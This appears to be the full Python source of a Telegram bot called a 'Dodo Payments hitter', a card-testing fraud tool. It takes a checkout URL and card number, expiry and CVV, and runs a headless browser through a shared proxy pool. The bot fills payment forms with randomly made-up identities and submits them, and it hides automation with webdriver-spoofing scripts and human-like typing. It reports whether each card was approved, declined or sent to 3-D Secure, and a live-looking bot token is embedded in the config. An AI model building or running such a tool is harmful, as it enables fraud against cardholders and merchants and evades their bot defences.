#!/usr/bin/env python3
"""
Dodo Payments Telegram Hitter
GLOBAL PROXY POOL BUILD: Users can add proxies via /setproxy.
Proxies are tested, shared globally, and shown via /showproxies.
"""

import asyncio
import base64
import json
import logging
import os
import random
import re
import time
from concurrent.futures import ThreadPoolExecutor
from typing import Optional, Dict, Any, Tuple

from playwright.async_api import async_playwright, Page, Browser
import telebot
from telebot import apihelper
from telebot.types import Message

# ────────────────────────────────────────────────
# CONFIG
# ────────────────────────────────────────────────
BOT_TOKEN = "9113937229:AAHd5T5kyURydTUGcdDYJv78IX0QXCOrsl4"
PROXY_DB = "proxy_pool.json"

apihelper.SESSION_TIME_TO_LIVE = 5 * 60

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
    datefmt="%H:%M:%S"
)
log = logging.getLogger("dodo")

executor = ThreadPoolExecutor(max_workers=3)

# ────────────────────────────────────────────────
# GLOBAL PROXY POOL MANAGER
# ────────────────────────────────────────────────
def load_proxies():
    if not os.path.exists(PROXY_DB):
        return []
    try:
        with open(PROXY_DB, "r") as f:
            return json.load(f)
    except Exception:
        return []

def save_proxies(proxies):
    with open(PROXY_DB, "w") as f:
        json.dump(proxies, f, indent=4)

def get_random_proxy():
    proxies = load_proxies()
    if not proxies:
        return None
    return random.choice(proxies)

def format_proxy_for_playwright(proxy_url):
    if not proxy_url:
        return None
    try:
        if "@" in proxy_url:
            scheme, rest = proxy_url.split("://")
            auth, server = rest.split("@")
            user, pwd = auth.split(":")
            return {
                "server": f"{scheme}://{server}",
                "username": user,
                "password": pwd
            }
        else:
            return {"server": proxy_url}
    except Exception:
        return None

async def test_proxy(proxy_url):
    """Tests if the proxy is working by hitting a lightweight endpoint."""
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if not proxy_dict:
        return False, "Invalid format"
    
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox"])
            context = await browser.new_context(proxy=proxy_dict)
            page = await context.new_page()
            
            # Timeout to avoid hanging
            await page.goto("http://ip-api.com/json", timeout=10000)
            content = await page.inner_text("body")
            await browser.close()
            
            if "query" in content:
                return True, "Working"
            return False, "Blocked by target"
    except Exception as e:
        log.warning(f"Proxy test failed for {proxy_url}: {e}")
        return False, str(e)[:50]

# ────────────────────────────────────────────────
# IDENTITY POOLS
# ────────────────────────────────────────────────
FIRST_NAMES = ["James","Olivia","Liam","Emma","Noah","Ava","Mateo","Sofia","Lucas","Isabella","Arjun","Priya","Omar","Fatima","Hiro","Yuki","Luca","Giulia","Pierre","Chloe","Wei","Mei","Raj","Ananya","Carlos","Elena","Ethan","Mia","Benjamin","Charlotte"]
LAST_NAMES = ["Smith","Johnson","Williams","Brown","Garcia","Martinez","Lee","Kim","Patel","Sharma","Ali","Hassan","Tanaka","Sato","Rossi","Ferrari","Dubois","Laurent","Müller","Schmidt","Singh","Chen","Rodriguez","Nguyen","Wilson","Anderson","Taylor","Thomas","Moore","Jackson"]
EMAIL_DOMAINS = ["gmail.com","outlook.com","proton.me","yahoo.com","icloud.com"]

COUNTRY_NAMES = {"US":"United States","GB":"United Kingdom","CA":"Canada","DE":"Germany","FR":"France","IN":"India","AU":"Australia"}
PHONE_PREFIX = {"US":"+1","CA":"+1","GB":"+44","DE":"+49","FR":"+33","IN":"+91","AU":"+61"}

COUNTRY_DATA = {
    "US": {"name":"United States","cities":["New York","Los Angeles","Chicago","Houston","Phoenix","Philadelphia","San Antonio","San Diego","Dallas","San Jose"],"states":["NY","CA","TX","FL","IL","PA","OH","GA","NC","MI","NJ","VA","WA","AZ","MA","TN","IN","MO","MD","WI"],"postal_fmt":"us_zip"},
    "GB": {"name":"United Kingdom","cities":["London","Manchester","Birmingham","Leeds","Liverpool","Glasgow","Edinburgh","Bristol","Sheffield","Newcastle"],"states":["Greater London","Greater Manchester","West Midlands","West Yorkshire","Merseyside","Tyne and Wear","South Yorkshire"],"postal_fmt":"uk_postcode"},
    "CA": {"name":"Canada","cities":["Toronto","Vancouver","Montreal","Calgary","Ottawa","Edmonton","Winnipeg","Quebec City","Hamilton","Halifax"],"states":["ON","QC","BC","AB","MB","SK","NS","NB","NL","PE"],"postal_fmt":"ca_postal"},
    "DE": {"name":"Germany","cities":["Berlin","Munich","Hamburg","Frankfurt","Cologne","Stuttgart","Düsseldorf","Dortmund","Essen","Leipzig"],"states":["Berlin","Bayern","Hamburg","Hessen","Nordrhein-Westfalen","Baden-Württemberg","Niedersachsen","Sachsen"],"postal_fmt":"de_plz"},
    "FR": {"name":"France","cities":["Paris","Lyon","Marseille","Toulouse","Nice","Nantes","Strasbourg","Montpellier","Bordeaux","Lille"],"states":["Île-de-France","Auvergne-Rhône-Alpes","Occitanie","Nouvelle-Aquitaine","Hauts-de-France","Grand Est"],"postal_fmt":"fr_code"},
    "IN": {"name":"India","cities":["Mumbai","Delhi","Bangalore","Chennai","Hyderabad","Pune","Kolkata","Ahmedabad","Jaipur","Surat"],"states":["MH","DL","KA","TN","TS","GJ","WB","RJ","UP","KL"],"postal_fmt":"in_pin"},
    "AU": {"name":"Australia","cities":["Sydney","Melbourne","Brisbane","Perth","Adelaide","Gold Coast","Canberra","Newcastle","Wollongong","Hobart"],"states":["NSW","VIC","QLD","WA","SA","ACT","TAS","NT"],"postal_fmt":"au_postcode"},
}

# ────────────────────────────────────────────────
# GENERATORS
# ────────────────────────────────────────────────
def generate_postal(country: str) -> str:
    fmt = COUNTRY_DATA.get(country, {}).get("postal_fmt", "us_zip")
    if fmt == "us_zip": return f"{random.randint(10000, 99999)}"
    if fmt == "uk_postcode":
        L = "ABCDEFGHJKLMNPRSTUVWXYZ"; L2 = "ABDEFGHJLNPQRSTUWXYZ"
        return f"{random.choice(L)}{random.randint(1,9)}{random.choice(L)} {random.randint(1,9)}{random.choice(L2)}{random.choice(L2)}"
    if fmt == "ca_postal":
        L = "ABCEGHJKLMNPRSTVXY"; L2 = "ABCEGHJKLMNPRSTVWXYZ"
        return f"{random.choice(L)}{random.randint(0,9)}{random.choice(L2)} {random.randint(0,9)}{random.choice(L2)}{random.randint(0,9)}"
    if fmt == "de_plz": return f"{random.randint(10000, 99999)}"
    if fmt == "fr_code": return f"{random.randint(0, 99999):05d}"
    if fmt == "in_pin": return f"{random.randint(100000, 999999)}"
    if fmt == "au_postcode": return f"{random.randint(1000, 9999)}"
    return f"{random.randint(10000, 99999)}"

def generate_phone(country: str) -> str:
    prefix = PHONE_PREFIX.get(country, "+1")
    if country in ("US","CA"): return f"{prefix}{random.randint(2000000000, 9999999999)}"
    if country == "GB": return f"{prefix}{random.randint(7000000000, 7999999999)}"
    if country == "DE": return f"{prefix}{random.randint(1500000000, 1799999999)}"
    if country == "FR": return f"{prefix}{random.randint(600000000, 799999999)}"
    if country == "IN": return f"{prefix}{random.randint(6000000000, 9999999999)}"
    if country == "AU": return f"{prefix}{random.randint(400000000, 499999999)}"
    return f"{prefix}{random.randint(2000000000, 9999999999)}"

def generate_identity(country: str = "US") -> Dict[str, str]:
    first = random.choice(FIRST_NAMES); last  = random.choice(LAST_NAMES)
    digits = random.randint(10, 9999)
    email = f"{first.lower()}.{last.lower()}{digits}@{random.choice(EMAIL_DOMAINS)}"
    street = f"{random.randint(1,9999)} {random.choice(['Main','Oak','Maple','Cedar','Pine','Elm','Washington','Lake','Hill','Park','River','Sunset'])} {random.choice(['St','Ave','Rd','Blvd','Ln','Dr','Way','Ct'])}"
    data = COUNTRY_DATA.get(country, COUNTRY_DATA["US"])
    return {"first":first,"last":last,"full_name":f"{first} {last}","email":email,"street":street,"city":random.choice(data["cities"]),"state":random.choice(data["states"]),"postal":generate_postal(country),"country":country}

# ────────────────────────────────────────────────
# PARSER
# ────────────────────────────────────────────────
def parse_message(text: str) -> Tuple[Optional[Dict], Optional[str]]:
    text = text.strip()
    url_match = re.search(r'https?://[^\s<>"\']+', text)
    if not url_match: return None, "No checkout URL found"
    url = url_match.group(0).rstrip(".,;)")
    card_match = re.search(r'\b(\d[\d \-]{11,22}\d)\b', text)
    if not card_match: return None, "No card number found"
    card = re.sub(r'\D', '', card_match.group(1))
    if not (13 <= len(card) <= 19): return None, f"Card length invalid ({len(card)})"
    rest = text.replace(card_match.group(1), " ")
    month = year = None
    exp_match = re.search(r'\b(\d{1,2})\s*[/\-\s]\s*(\d{2,4})\b', rest)
    if exp_match:
        month = exp_match.group(1).zfill(2); y = exp_match.group(2)
        year = y if len(y) == 4 else "20" + y
    else:
        for t in re.findall(r'\b(\d{1,4})\b', rest):
            if month is None and 1 <= int(t) <= 12: month = t.zfill(2)
            elif year is None and ((len(t)==4 and 2020<=int(t)<=2040) or (len(t)==2 and 20<=int(t)<=40)): year = t if len(t)==4 else "20" + t
    cvv = None; consumed = {month, year, year[-2:] if year else None}
    for tok in re.findall(r'\b(\d{3,4})\b', rest):
        if tok not in consumed and tok != card[-4:]: cvv = tok; break
    email_match = re.search(r'[\w.\-]+@[\w.\-]+\.\w+', text)
    email = email_match.group(0) if email_match else None
    if not month or not year or not cvv: return None, f"Missing fields — month={month} year={year} cvv={cvv}"
    return {"url":url,"card":card,"month":month,"year":year,"cvv":cvv,"email":email}, None

# ────────────────────────────────────────────────
# PLAYWRIGHT HELPERS
# ────────────────────────────────────────────────
async def human_type(locator, text: str):
    await locator.click(timeout=3000); await locator.fill("")
    for ch in str(text): await locator.type(ch, delay=random.randint(30, 55))

async def find_first_visible(page: Page, selectors: list, timeout: int = 1500):
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if await loc.is_visible(timeout=timeout): return loc
        except Exception: continue
    return None

async def find_first_visible_any_frame(page: Page, selectors: list, timeout: int = 1200):
    for frame in page.frames:
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=timeout): return frame, loc
            except Exception: continue
    return None, None

async def fill_any_frame(page: Page, selectors: list, value: str) -> bool:
    if await fill_select_or_input(page, selectors, value): return True
    frame, loc = await find_first_visible_any_frame(page, selectors, 1000)
    if not loc: return False
    try:
        tag = await loc.evaluate("el => el.tagName.toLowerCase()")
        if tag == "select":
            try: await loc.select_option(label=value)
            except Exception: await loc.select_option(value=value)
        else:
            await loc.click(timeout=2000); await loc.fill("")
            for ch in str(value): await loc.type(ch, delay=random.randint(30, 55))
        return True
    except Exception: return False

async def fill_any_frame_human(page: Page, selectors: list, value: str, timeout: int = 4000) -> bool:
    loc = await find_first_visible(page, selectors, 1500)
    if loc:
        try: await human_type(loc, value); return True
        except Exception: pass
    frame, loc = await find_first_visible_any_frame(page, selectors, timeout)
    if not loc: return False
    try:
        tag = await loc.evaluate("el => el.tagName.toLowerCase()")
        if tag == "select":
            try: await loc.select_option(label=value)
            except Exception: await loc.select_option(value=value)
        else:
            await loc.click(timeout=3000); await loc.fill("")
            for ch in str(value): await loc.type(ch, delay=random.randint(30, 55))
        return True
    except Exception: return False

async def detect_mode(page: Page) -> str:
    street_sels = ['input[autocomplete="address-line1"]','input[name*="street" i]','input[name*="address" i]:not([name*="email"])','input[id*="street" i]','input[placeholder*="street" i]','input[placeholder*="address" i]']
    postal_sels = ['input[autocomplete="postal-code"]','input[name*="zip" i]','input[name*="postal" i]','input[name*="postcode" i]','input[id*="zip" i]','input[placeholder*="zip" i]','input[placeholder*="postal" i]']
    country_sels = ['select[autocomplete="country"]','select[name*="country" i]','select[id*="country" i]']
    frame, _ = await find_first_visible_any_frame(page, street_sels, 800)
    if frame is not None: return "full"
    frame, _ = await find_first_visible_any_frame(page, postal_sels, 800)
    if frame is not None: return "minimal"
    frame, _ = await find_first_visible_any_frame(page, country_sels, 800)
    if frame is not None: return "country_only"
    return "unknown"

async def set_country(page: Page, code: str) -> bool:
    country_sels = ['select[autocomplete="country"]','select[name*="country" i]','select[id*="country" i]']
    loc = await find_first_visible(page, country_sels, 1500)
    if not loc:
        frame, loc = await find_first_visible_any_frame(page, country_sels, 1500)
        if not loc: return False
    label = COUNTRY_NAMES.get(code, code)
    try: await loc.select_option(label=label); return True
    except Exception: pass
    try: await loc.select_option(value=code); return True
    except Exception: pass
    try:
        options = await loc.evaluate("el => Array.from(el.options).map(o => ({v: o.value, t: (o.textContent || '').trim()}))")
        for opt in options:
            if opt["t"].lower() == label.lower() or opt["t"].lower() == code.lower():
                await loc.select_option(value=opt["v"]); return True
        for opt in options:
            if opt["t"].lower().startswith(label.lower()) or label.lower().startswith(opt["t"].lower()):
                await loc.select_option(value=opt["v"]); return True
    except Exception: pass
    return False

async def fill_select_or_input(page: Page, selectors: list, value: str):
    loc = await find_first_visible(page, selectors)
    if not loc: return False
    tag = await loc.evaluate("el => el.tagName.toLowerCase()")
    if tag == "select":
        try: await loc.select_option(label=value)
        except Exception:
            try: await loc.select_option(value=value)
            except Exception:
                for opt in await loc.locator("option").all_text_contents():
                    if value.lower() in opt.lower(): await loc.select_option(label=opt); break
    else: await human_type(loc, value)
    return True

async def has_visible_error(page: Page) -> bool:
    error_sels = ['[role="alert"]','[class*="error" i]','[class*="decline" i]','[class*="invalid" i]','[class*="failed" i]','[data-testid*="error" i]','.Toastify__toast--error','[class*="alert-danger" i]','[class*="payment-error" i]']
    for frame in page.frames:
        for sel in error_sels:
            try:
                loc = frame.locator(sel).first
                if await loc.is_visible(timeout=300):
                    txt = (await loc.inner_text()).lower()
                    if any(w in txt for w in ["declin","fail","invalid","error","insufficient","not author","do not honor","card was"]): return True
            except Exception: continue
    return False

# ────────────────────────────────────────────────
# MAIN HITTER
# ────────────────────────────────────────────────
async def hit_checkout(data: Dict[str, str]) -> Dict[str, Any]:
    url = data["url"]; card = data["card"]; month = data["month"]; year = data["year"]; cvv = data["cvv"]; forced_email = data.get("email")
    result = {"status": "ERROR", "url": url, "snippet": "", "screenshot_b64": None, "mode": "unknown", "identity": {}, "country": "US", "error": None, "proxy": "None"}
    
    # ── Proxy Pool ──
    proxy_url = get_random_proxy()
    proxy_dict = format_proxy_for_playwright(proxy_url)
    if proxy_dict: result["proxy"] = proxy_url

    browser: Optional[Browser] = None
    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--disable-blink-features=AutomationControlled","--no-sandbox","--disable-dev-shm-usage","--disable-infobars","--window-size=1280,900","--disable-gpu"])
            context = await browser.new_context(
                viewport={"width":1280,"height":900}, 
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36", 
                locale="en-US", 
                timezone_id="America/New_York",
                proxy=proxy_dict 
            )
            await context.add_init_script("Object.defineProperty(navigator, 'webdriver', { get: () => undefined }); Object.defineProperty(navigator, 'plugins', { get: () => [1,2,3,4,5] }); Object.defineProperty(navigator, 'languages', { get: () => ['en-US','en'] }); window.chrome = { runtime: {} };")
            page = await context.new_page()
            
            log.info(f"Hitting {url} via proxy: {proxy_url if proxy_url else 'Direct'}")
            
            await page.goto(url, wait_until="domcontentloaded", timeout=30000); await asyncio.sleep(2.5)

            card_sels = ['input[autocomplete="cc-number"]','input[data-elements-stable-field-name="cardNumber"]','input[name*="cardnumber" i]','input[name*="card" i][name*="number" i]','input[placeholder*="card number" i]','input[inputmode="numeric"][maxlength="19"]','input[name="number"]']
            card_ok = await fill_any_frame_human(page, card_sels, card, timeout=8000)
            if not card_ok:
                await asyncio.sleep(2); card_ok = await fill_any_frame_human(page, card_sels, card, timeout=5000)
            if not card_ok:
                result["error"] = "checkout form did not load (bad proxy or block)"; result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode(); return result

            exp_combined = ['input[autocomplete="cc-exp"]','input[data-elements-stable-field-name="cardExpiry"]','input[placeholder*="mm" i][placeholder*="yy" i]','input[name*="exp" i]','input[placeholder*="expiry" i]']
            exp_ok = await fill_any_frame_human(page, exp_combined, f"{month}/{year[-2:]}", timeout=2500)
            if not exp_ok:
                await fill_any_frame(page, ['select[name*="month" i]','input[name*="month" i]','select[id*="month" i]'], month)
                await fill_any_frame(page, ['select[name*="year" i]','input[name*="year" i]','select[id*="year" i]'], year)

            cvv_sels = ['input[autocomplete="cc-csc"]','input[data-elements-stable-field-name="cardCvc"]','input[name*="cvv" i]','input[name*="cvc" i]','input[placeholder*="cvv" i]','input[placeholder*="cvc" i]','input[placeholder*="security" i]']
            await fill_any_frame_human(page, cvv_sels, cvv, timeout=2500)

            country_code = "US"
            try:
                cs = await find_first_visible(page, ['select[autocomplete="country"]','select[name*="country" i]','select[id*="country" i]'], 800)
                if not cs: _, cs = await find_first_visible_any_frame(page, ['select[autocomplete="country"]','select[name*="country" i]','select[id*="country" i]'], 800)
                if cs:
                    raw = await cs.evaluate("el => (el.options[el.selectedIndex]?.text || el.value || '').trim()"); rl = raw.lower()
                    for code, name in COUNTRY_NAMES.items():
                        if rl == name.lower() or rl == code.lower(): country_code = code; break
            except Exception: pass

            identity = generate_identity(country_code)
            if forced_email: identity["email"] = forced_email
            result["identity"] = identity; result["country"] = country_code

            await fill_any_frame(page, ['input[type="email"]','input[autocomplete="email"]','input[name*="email" i]'], identity["email"])
            await fill_any_frame(page, ['input[autocomplete="cc-name"]','input[autocomplete="name"]','input[name*="name" i]:not([name*="card"])'], identity["full_name"])

            try:
                for fr in page.frames:
                    try: await fr.evaluate("window.scrollBy(0, 400)")
                    except Exception: pass
                await page.mouse.wheel(0, 350); await asyncio.sleep(1.0)
            except Exception: pass

            mode = await detect_mode(page); result["mode"] = mode

            postal_sels = ['input[autocomplete="postal-code"]','input[name*="zip" i]','input[name*="postal" i]','input[name*="postcode" i]','input[id*="zip" i]','input[placeholder*="zip" i]','input[placeholder*="postal" i]']
            street_sels = ['input[autocomplete="address-line1"]','input[name*="street" i]','input[name*="address" i]:not([name*="email"])','input[id*="street" i]']
            city_sels = ['input[autocomplete="address-level2"]','input[name*="city" i]','input[id*="city" i]']
            state_sels = ['select[autocomplete="address-level1"]','input[autocomplete="address-level1"]','select[name*="state" i]:not([name*="statement"])','input[name*="state" i]','select[name*="province" i]']

            if mode == "full":
                await fill_any_frame(page, street_sels, identity["street"]); await fill_any_frame(page, city_sels, identity["city"]); await fill_any_frame(page, state_sels, identity["state"])
                await set_country(page, identity["country"]); await asyncio.sleep(0.8)
                await fill_any_frame(page, state_sels, identity["state"]); await fill_any_frame(page, postal_sels, identity["postal"])
            elif mode == "minimal":
                await set_country(page, identity["country"]); await asyncio.sleep(1.2); await fill_any_frame(page, postal_sels, identity["postal"])
            elif mode == "country_only":
                await set_country(page, identity["country"]); await asyncio.sleep(1.0)
                frame, loc = await find_first_visible_any_frame(page, postal_sels, 1500)
                if loc: await fill_any_frame(page, postal_sels, identity["postal"]); result["mode"] = "minimal"
            else:
                await set_country(page, identity["country"]); await asyncio.sleep(0.8); await fill_any_frame(page, postal_sels, identity["postal"])

            await asyncio.sleep(0.4)
            phone_frame, phone_loc = await find_first_visible_any_frame(page, ['input[type="tel"]','input[name*="phone" i]','input[autocomplete="tel"]'], 800)
            if phone_loc:
                try:
                    if await phone_loc.evaluate("el => el.required || el.getAttribute('aria-required') === 'true'") or not await phone_loc.evaluate("el => el.value"):
                        phone = generate_phone(identity["country"])
                        await phone_loc.click(timeout=2000); await phone_loc.fill("")
                        for ch in str(phone): await phone_loc.type(ch, delay=random.randint(30, 55))
                except Exception: pass

            submit_sels = ['button[type="submit"]:visible','button:has-text("Pay"):visible','button:has-text("Complete"):visible','button:has-text("Place order"):visible','button:has-text("Subscribe"):visible','button:has-text("Buy"):visible','button[id*="pay" i]:visible','button[class*="submit" i]:visible','button[class*="pay" i]:visible']
            original_url = page.url
            submit_loc = await find_first_visible(page, submit_sels, 2000)
            if submit_loc: await submit_loc.click()
            else:
                sub_frame, sub_loc = await find_first_visible_any_frame(page, submit_sels, 1500)
                if sub_loc:
                    try: await sub_loc.click()
                    except Exception: await page.keyboard.press("Enter")
                else: await page.keyboard.press("Enter")

            status = "UNKNOWN"; snippet = ""
            for i in range(16):
                await asyncio.sleep(0.4 if i == 0 else 1.0)
                try:
                    bodies = []
                    for fr in page.frames:
                        try: bodies.append(await fr.inner_text("body"))
                        except Exception: pass
                    body = " ".join(bodies).lower()
                except Exception: body = ""
                snippet = body[:800]; current_url = page.url

                for frame in page.frames:
                    furl = frame.url.lower()
                    if any(k in furl for k in ["3ds","acs","challenge","verified","secure"]): status = "3DS_REQUIRED"; break
                    try:
                        if await frame.locator('input[placeholder*="otp" i], input[placeholder*="code" i], input[placeholder*="verif" i]').count() > 0: status = "3DS_REQUIRED"; break
                    except Exception: pass
                if status == "3DS_REQUIRED": break
                try:
                    if await page.locator('button:has-text("Verify"), button:has-text("Authenticate"), input[placeholder*="otp" i]').count() > 0: status = "3DS_REQUIRED"; break
                except Exception: pass

                if await has_visible_error(page): status = "DECLINED"; break
                if any(w in body for w in ["success","approved","thank you","confirmed","order received","payment complete","transaction successful"]): status = "APPROVED"; break
                if current_url != original_url and "checkout" not in current_url.lower(): status = "APPROVED"; break

            result["status"] = status; result["url"] = page.url; result["snippet"] = snippet
            result["screenshot_b64"] = base64.b64encode(await page.screenshot(full_page=True)).decode()
    except Exception as e:
        result["error"] = str(e); result["status"] = "ERROR"
        if browser:
            try:
                pages = browser.contexts[0].pages if browser.contexts else []
                if pages: result["screenshot_b64"] = base64.b64encode(await pages[0].screenshot(full_page=True)).decode()
            except Exception: pass
    finally:
        if browser: await browser.close()
    return result

# ────────────────────────────────────────────────
# TELEGRAM BOT
# ────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

@bot.message_handler(commands=["start", "help"])
def cmd_start(message: Message):
    bot.reply_to(message,
        "<b>Dodo Hitter (Global Proxy Pool)</b>\n\n"
        "Send hit:\n"
        "<code>checkout_url card|mm|yyyy|cvv</code>\n\n"
        "Proxy commands:\n"
        "• <code>/setproxy</code> - Add a working proxy\n"
        "• <code>/showproxies</code> - View active proxies"
    )

@bot.message_handler(commands=["setproxy"])
def cmd_setproxy(message: Message):
    msg = bot.reply_to(message, "⚙️ Send the proxy in format: <code>http://user:pass@ip:port</code> or <code>http://ip:port</code>\n\nSend /cancel to abort.")
    bot.register_next_step_handler(msg, process_proxy_input)

def process_proxy_input(message: Message):
    if message.text == "/cancel":
        bot.reply_to(message, "❌ Proxy addition cancelled.")
        return

    proxy_url = message.text.strip()
    if not proxy_url.startswith("http") and not proxy_url.startswith("socks"):
        bot.reply_to(message, "❌ Invalid format. Must start with http:// or socks5://")
        return

    status_msg = bot.reply_to(message, f"⏳ Testing proxy... Please wait.")
    
    def _run_test():
        return asyncio.run(test_proxy(proxy_url))

    fut = executor.submit(_run_test)

    def _callback(fut):
        try:
            is_working, reason = fut.result()
        except Exception as e:
            is_working, reason = False, str(e)

        if is_working:
            proxies = load_proxies()
            if proxy_url not in proxies:
                proxies.append(proxy_url)
                save_proxies(proxies)
                bot.edit_message_text(f"✅ Proxy working! Added to Global Pool.\nTotal proxies: {len(proxies)}", message.chat.id, status_msg.message_id)
            else:
                bot.edit_message_text(f"⚠️ Proxy already exists in pool.", message.chat.id, status_msg.message_id)
        else:
            bot.edit_message_text(f"❌ Proxy failed test: {reason}", message.chat.id, status_msg.message_id)

    fut.add_done_callback(_callback)

@bot.message_handler(commands=["showproxies"])
def cmd_showproxies(message: Message):
    proxies = load_proxies()
    if not proxies:
        bot.reply_to(message, "No proxies in pool yet. Add one with /setproxy.")
        return

    text = f"🌐 <b>Global Proxy Pool ({len(proxies)} active)</b>\n\n"
    for p in proxies:
        text += f"<code>{p}</code>\n"
    
    if len(text) > 4000:
        text = text[:3900] + "\n... and more (file has full list)"
        
    bot.reply_to(message, text)

def _run_hit(parsed: dict) -> dict:
    return asyncio.run(hit_checkout(parsed))

@bot.message_handler(func=lambda m: True)
def handle_message(message: Message):
    text = message.text or ""
    parsed, err = parse_message(text)
    if err:
        bot.reply_to(message, f"❌ {err}")
        return

    masked = parsed["card"][-4:]
    status_msg = bot.reply_to(message, f"⏳ Hitting … <code>•••• {masked}</code>")

    def _callback(fut):
        try:
            result = fut.result()
        except Exception as e:
            bot.edit_message_text(f"❌ Runner error: {e}", message.chat.id, status_msg.message_id)
            return

        status = result["status"]
        mode = result.get("mode", "?")
        snippet = (result.get("snippet") or "")[:300].replace("<", "&lt;").replace(">", "&gt;")
        ident = result.get("identity", {})
        email = ident.get("email", "")
        country = result.get("country", "?")
        proxy_used = result.get("proxy", "None")
        emoji = {"APPROVED":"✅","DECLINED":"❌","3DS_REQUIRED":"🔐","UNKNOWN":"❓","ERROR":"💥"}.get(status, "•")

        text_out = (
            f"{emoji} <b>{status}</b>\n"
            f"Mode: <code>{mode}</code>\n"
            f"Country: <code>{country}</code>\n"
            f"Card: <code>•••• {masked}</code>\n"
            f"Email: <code>{email}</code>\n"
            f"Proxy: <code>{proxy_used}</code>\n"
        )
        
        if result.get("error"): text_out += f"Error: <code>{result['error']}</code>\n"
        if snippet: text_out += f"\n<pre>{snippet}</pre>"

        try: bot.edit_message_text(text_out, message.chat.id, status_msg.message_id)
        except Exception: pass

        if result.get("screenshot_b64"):
            try:
                import io
                photo = io.BytesIO(base64.b64decode(result["screenshot_b64"]))
                photo.name = "result.png"
                bot.send_photo(message.chat.id, photo, caption=f"{status} | {mode} | {country}")
            except Exception: pass

    fut = executor.submit(_run_hit, parsed)
    fut.add_done_callback(_callback)

if __name__ == "__main__":
    log.info("Dodo Hitter bot starting (Global Pool)...")
    while True:
        try:
            bot.infinity_polling(timeout=60, long_polling_timeout=60, none_stop=True)
        except Exception as e:
            log.error(f"Polling crashed: {e}. Restarting in 5s…")
            time.sleep(5)
